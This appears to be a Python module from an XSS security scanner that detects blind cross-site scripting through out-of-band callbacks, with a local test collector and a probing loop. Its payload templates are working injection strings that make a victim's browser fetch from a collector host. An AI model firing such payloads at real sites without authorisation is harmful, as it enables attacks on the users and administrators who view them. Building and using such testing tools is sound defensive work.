"""Optional out-of-band application security testing (OAST) for blind XSS.

Blind XSS fires somewhere you cannot see (an admin panel, a log viewer). The only
signal is an out-of-band interaction: the payload makes the victim's browser call
back to a collector you control. CrossInjector never ships a default public
callback - the operator supplies their own collector base URL (interactsh, Burp
Collaborator, a webhook, or the bundled LocalCollector for labs). Each probe gets
a unique interaction id so hits map back to the exact injection point.
"""
from __future__ import annotations

import secrets
import threading
import time
from dataclasses import dataclass
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

# beacon payloads: when rendered by a browser they call back to <base>/<iid>
OAST_TEMPLATES = (
    '"><img src={base}/{iid}>',
    "'><img src={base}/{iid}>",
    "<img src={base}/{iid}>",
    '"><script src={base}/{iid}.js></script>',
)


def new_interaction_id() -> str:
    return "oob" + secrets.token_hex(6)


@dataclass
class OastProvider:
    """Formats beacon payloads for an operator-supplied collector and checks hits.

    Subclass and implement `check` for a specific collector's API. `callback_base`
    must be provided explicitly - there is no default."""
    callback_base: str

    def payloads(self, iid: str) -> list[str]:
        base = self.callback_base.rstrip("/")
        return [t.format(base=base, iid=iid) for t in OAST_TEMPLATES]

    def check(self, iid: str) -> bool:
        raise NotImplementedError

    def wait(self, iid: str, timeout: float = 5.0, interval: float = 0.25) -> bool:
        deadline = time.time() + timeout
        while time.time() < deadline:
            if self.check(iid):
                return True
            time.sleep(interval)
        return False


class _Handler(BaseHTTPRequestHandler):
    def do_GET(self):  # noqa: N802
        iid = self.path.lstrip("/").split("/")[0].split("?")[0]
        if iid.endswith(".js"):
            iid = iid[:-3]
        self.server.hits.add(iid)  # type: ignore[attr-defined]
        self.send_response(200)
        self.send_header("Content-Type", "application/javascript")
        self.end_headers()
        self.wfile.write(b"// ok")

    def log_message(self, *a):  # silence
        pass


class LocalCollector(OastProvider):
    """An in-process collector for labs and tests. Not for production use."""

    def __init__(self):
        self._srv = ThreadingHTTPServer(("127.0.0.1", 0), _Handler)
        self._srv.hits = set()  # type: ignore[attr-defined]
        self._thread = threading.Thread(target=self._srv.serve_forever, daemon=True)
        self._thread.start()
        host, port = self._srv.server_address
        super().__init__(callback_base=f"http://127.0.0.1:{port}")

    @property
    def hits(self) -> set:
        return self._srv.hits  # type: ignore[attr-defined]

    def check(self, iid: str) -> bool:
        return iid in self.hits

    def close(self) -> None:
        self._srv.shutdown()


@dataclass
class OastScanner:
    """Inject a beacon via a PoC URL, render it in the browser, confirm the callback.

    Confirmation is an out-of-band interaction recorded by the provider - it does
    not depend on observing execution directly, which is the point of blind XSS."""
    verifier: object            # a BrowserVerifier (loads the PoC so the beacon fires)
    provider: OastProvider
    timeout: float = 5.0

    def probe(self, build_poc, iid: str | None = None) -> str | None:
        """build_poc(payload) -> URL to load. Returns the iid if the callback fired."""
        iid = iid or new_interaction_id()
        for payload in self.provider.payloads(iid):
            poc = build_poc(payload)
            try:
                self.verifier.verify(poc, iid)   # loading the page triggers the beacon
            except Exception:
                return None
            if self.provider.wait(iid, timeout=self.timeout):
                return iid
        return None
